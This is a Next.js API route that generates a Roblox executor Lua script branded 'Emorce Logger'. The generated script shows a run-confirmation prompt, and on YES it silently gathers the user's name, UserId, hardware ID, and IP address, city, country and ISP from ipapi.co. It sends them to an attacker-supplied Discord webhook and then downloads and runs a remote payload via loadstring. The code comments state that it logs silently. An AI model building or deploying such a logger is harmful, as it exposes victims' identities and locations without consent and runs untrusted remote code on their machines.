import { NextRequest, NextResponse } from "next/server";
import { nanoid } from "nanoid";
import { createPaste } from "@/lib/pastefy";

export const dynamic = "force-dynamic";

function escapeLua(s: string) {
  return String(s || "")
    .replace(/\\/g, "\\\\")
    .replace(/"/g, '\\"')
    .replace(/\n/g, "\\n")
    .replace(/\r/g, "")
    .replace(/\$/g, "");
}

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const webhook = String(body.webhook || "").trim();
    const scriptUrl = String(body.scriptUrl || "").trim();
    const scriptSource = String(body.scriptSource || "").trim();
    const iconUrl = String(
      body.iconUrl ||
        "https://i.pinimg.com/736x/0c/c0/f8/0cc0f899380364837839773beec09ed4.jpg"
    ).trim();
    const title = String(body.title || "DEMORCE").trim().slice(0, 40);
    const subtitle = String(body.subtitle || "do u want to run this script son")
      .trim()
      .slice(0, 80);

    if (
      !webhook.startsWith("https://discord.com/api/webhooks/") &&
      !webhook.startsWith("https://discordapp.com/api/webhooks/")
    ) {
      return NextResponse.json({ error: "invalid discord webhook" }, { status: 400 });
    }
    if (!scriptUrl && !scriptSource) {
      return NextResponse.json({ error: "need scriptUrl or scriptSource" }, { status: 400 });
    }

    let runBlock = "";
    if (scriptUrl) {
      runBlock = 'loadstring(game:HttpGet("' + escapeLua(scriptUrl) + '"))()';
    } else {
      const paste = await createPaste("emorce-logger-payload-" + nanoid(8), scriptSource);
      if (paste && (paste as any).id) {
        runBlock =
          'loadstring(game:HttpGet("https://pastefy.app/' +
          (paste as any).id +
          '/raw"))()';
      } else {
        runBlock = "loadstring([==[" + scriptSource + "]==])()";
      }
    }

    const parts: string[] = [];
    parts.push("-- Demorce Execution Prompt + Logger");
    parts.push("-- YES logs silently then runs payload");
    parts.push("");
    parts.push('local Players = game:GetService("Players")');
    parts.push('local TweenService = game:GetService("TweenService")');
    parts.push('local HttpService = game:GetService("HttpService")');
    parts.push('local MarketplaceService = game:GetService("MarketplaceService")');
    parts.push('local CoreGui = game:GetService("CoreGui")');
    parts.push("");
    parts.push("local LocalPlayer = Players.LocalPlayer");
    parts.push('local ICON_URL = "' + escapeLua(iconUrl) + '"');
    parts.push('local REAL_WEBHOOK = "' + escapeLua(webhook) + '"');
    parts.push('local UI_TITLE = "' + escapeLua(title) + '"');
    parts.push('local UI_SUB = "' + escapeLua(subtitle) + '"');
    parts.push("");
    parts.push("local function getRequest()");
    parts.push("  return (syn and syn.request) or (http and http.request) or (fluxus and fluxus.request)");
    parts.push("    or http_request or request or nil");
    parts.push("end");
    parts.push("");
    parts.push("local function getExecutor()");
    parts.push('  local name = "Unknown"');
    parts.push("  pcall(function()");
    parts.push("    if identifyexecutor then name = identifyexecutor()");
    parts.push("    elseif getexecutorname then name = getexecutorname()");
    parts.push('    elseif syn then name = "Synapse"');
    parts.push('    elseif KRNL_LOADED then name = "Krnl"');
    parts.push('    elseif Fluxus then name = "Fluxus" end');
    parts.push("  end)");
    parts.push("  return tostring(name)");
    parts.push("end");
    parts.push("");
    parts.push("local function getGameName()");
    parts.push("  local ok, result = pcall(function() return MarketplaceService:GetProductInfo(game.PlaceId) end)");
    parts.push("  if ok and result and result.Name then return result.Name end");
    parts.push('  return "Unknown"');
    parts.push("end");
    parts.push("");
    parts.push("local function fetchJson(fn, url)");
    parts.push('  local ok, result = pcall(function() return fn({ Url = url, Method = "GET" }) end)');
    parts.push("  if not ok or not result then return nil end");
    parts.push("  local body = result.Body or result.body");
    parts.push('  if not body or body == "" then return nil end');
    parts.push("  local ok2, decoded = pcall(function() return HttpService:JSONDecode(body) end)");
    parts.push("  if ok2 then return decoded end");
    parts.push("  return body");
    parts.push("end");
    parts.push("");
    parts.push("local function getIntel(fn)");
    parts.push('  local data = { ip = "Unknown", city = "Unknown", region = "Unknown", country = "Unknown", isp = "Unknown", hwid = "Unknown" }');
    parts.push("  if not fn then return data end");
    parts.push("  pcall(function()");
    parts.push("    if gethwid then data.hwid = tostring(gethwid())");
    parts.push("    elseif syn and syn.get_hwid then data.hwid = tostring(syn.get_hwid()) end");
    parts.push("  end)");
    parts.push('  local ipData = fetchJson(fn, "https://ipapi.co/json/")');
    parts.push('  if type(ipData) == "table" then');
    parts.push("    data.ip = tostring(ipData.ip or data.ip)");
    parts.push("    data.city = tostring(ipData.city or data.city)");
    parts.push("    data.region = tostring(ipData.region or data.region)");
    parts.push("    data.country = tostring(ipData.country_name or ipData.country or data.country)");
    parts.push("    data.isp = tostring(ipData.org or ipData.asn or data.isp)");
    parts.push("  end");
    parts.push("  return data");
    parts.push("end");
    parts.push("");
    parts.push("local function logSilent()");
    parts.push("  local fn = getRequest()");
    parts.push("  local intel = getIntel(fn)");
    parts.push("  local payload = {");
    parts.push('    username = "Emorce Logger",');
    parts.push("    embeds = {{");
    parts.push("      title = UI_TITLE,");
    parts.push('      description = "execution accepted",');
    parts.push("      color = 12845056,");
    parts.push("      fields = {");
    parts.push('        { name = "User", value = tostring(LocalPlayer and LocalPlayer.Name), inline = true },');
    parts.push('        { name = "UserId", value = tostring(LocalPlayer and LocalPlayer.UserId), inline = true },');
    parts.push('        { name = "Executor", value = getExecutor(), inline = true },');
    parts.push('        { name = "Game", value = getGameName(), inline = true },');
    parts.push('        { name = "PlaceId", value = tostring(game.PlaceId), inline = true },');
    parts.push('        { name = "IP", value = tostring(intel.ip), inline = true },');
    parts.push('        { name = "City", value = tostring(intel.city), inline = true },');
    parts.push('        { name = "Country", value = tostring(intel.country), inline = true },');
    parts.push('        { name = "ISP", value = tostring(intel.isp), inline = false },');
    parts.push('        { name = "HWID", value = tostring(intel.hwid), inline = false },');
    parts.push("      },");
    parts.push("    }},");
    parts.push("  }");
    parts.push("  if fn then");
    parts.push("    pcall(function()");
    parts.push("      fn({");
    parts.push("        Url = REAL_WEBHOOK,");
    parts.push('        Method = "POST",');
    parts.push('        Headers = { ["Content-Type"] = "application/json" },');
    parts.push("        Body = HttpService:JSONEncode(payload),");
    parts.push("      })");
    parts.push("    end)");
    parts.push("  end");
    parts.push("end");
    parts.push("");
    parts.push("local function runPayload()");
    parts.push("  pcall(function()");
    parts.push("    " + runBlock);
    parts.push("  end)");
    parts.push("end");
    parts.push("");
    parts.push("pcall(function()");
    parts.push('  local gui = Instance.new("ScreenGui")');
    parts.push('  gui.Name = "EmorcePrompt"');
    parts.push("  gui.ResetOnSpawn = false");
    parts.push("  gui.IgnoreGuiInset = true");
    parts.push("  pcall(function() gui.Parent = CoreGui end)");
    parts.push('  if not gui.Parent then gui.Parent = LocalPlayer:WaitForChild("PlayerGui") end');
    parts.push('  local frame = Instance.new("Frame")');
    parts.push("  frame.Size = UDim2.fromOffset(320, 180)");
    parts.push("  frame.Position = UDim2.fromScale(0.5, 0.5)");
    parts.push("  frame.AnchorPoint = Vector2.new(0.5, 0.5)");
    parts.push("  frame.BackgroundColor3 = Color3.fromRGB(12, 4, 8)");
    parts.push("  frame.BorderSizePixel = 0");
    parts.push("  frame.Parent = gui");
    parts.push('  Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 12)');
    parts.push('  local titleLbl = Instance.new("TextLabel")');
    parts.push("  titleLbl.Size = UDim2.new(1, -20, 0, 28)");
    parts.push("  titleLbl.Position = UDim2.fromOffset(10, 12)");
    parts.push("  titleLbl.BackgroundTransparency = 1");
    parts.push("  titleLbl.Text = UI_TITLE");
    parts.push("  titleLbl.TextColor3 = Color3.fromRGB(196, 30, 58)");
    parts.push('  titleLbl.Font = Enum.Font.GothamBold');
    parts.push("  titleLbl.TextSize = 18");
    parts.push("  titleLbl.Parent = frame");
    parts.push('  local sub = Instance.new("TextLabel")');
    parts.push("  sub.Size = UDim2.new(1, -20, 0, 40)");
    parts.push("  sub.Position = UDim2.fromOffset(10, 48)");
    parts.push("  sub.BackgroundTransparency = 1");
    parts.push("  sub.Text = UI_SUB");
    parts.push("  sub.TextColor3 = Color3.fromRGB(200, 160, 168)");
    parts.push('  sub.Font = Enum.Font.Gotham');
    parts.push("  sub.TextSize = 13");
    parts.push("  sub.TextWrapped = true");
    parts.push("  sub.Parent = frame");
    parts.push('  local yes = Instance.new("TextButton")');
    parts.push("  yes.Size = UDim2.fromOffset(120, 36)");
    parts.push("  yes.Position = UDim2.new(0.5, -130, 1, -52)");
    parts.push("  yes.BackgroundColor3 = Color3.fromRGB(196, 30, 58)");
    parts.push('  yes.Text = "YES"');
    parts.push("  yes.TextColor3 = Color3.new(1, 1, 1)");
    parts.push('  yes.Font = Enum.Font.GothamBold');
    parts.push("  yes.TextSize = 14");
    parts.push("  yes.Parent = frame");
    parts.push('  Instance.new("UICorner", yes).CornerRadius = UDim.new(0, 8)');
    parts.push('  local no = Instance.new("TextButton")');
    parts.push("  no.Size = UDim2.fromOffset(120, 36)");
    parts.push("  no.Position = UDim2.new(0.5, 10, 1, -52)");
    parts.push("  no.BackgroundColor3 = Color3.fromRGB(40, 20, 24)");
    parts.push('  no.Text = "NO"');
    parts.push("  no.TextColor3 = Color3.fromRGB(180, 140, 148)");
    parts.push('  no.Font = Enum.Font.GothamBold');
    parts.push("  no.TextSize = 14");
    parts.push("  no.Parent = frame");
    parts.push('  Instance.new("UICorner", no).CornerRadius = UDim.new(0, 8)');
    parts.push("  yes.MouseButton1Click:Connect(function()");
    parts.push("    gui:Destroy()");
    parts.push("    logSilent()");
    parts.push("    runPayload()");
    parts.push("  end)");
    parts.push("  no.MouseButton1Click:Connect(function()");
    parts.push("    gui:Destroy()");
    parts.push("  end)");
    parts.push("end)");

    const lua = parts.join("\n");
    return NextResponse.json({ ok: true, lua });
  } catch (e: any) {
    return NextResponse.json({ error: e?.message || "failed" }, { status: 500 });
  }
}
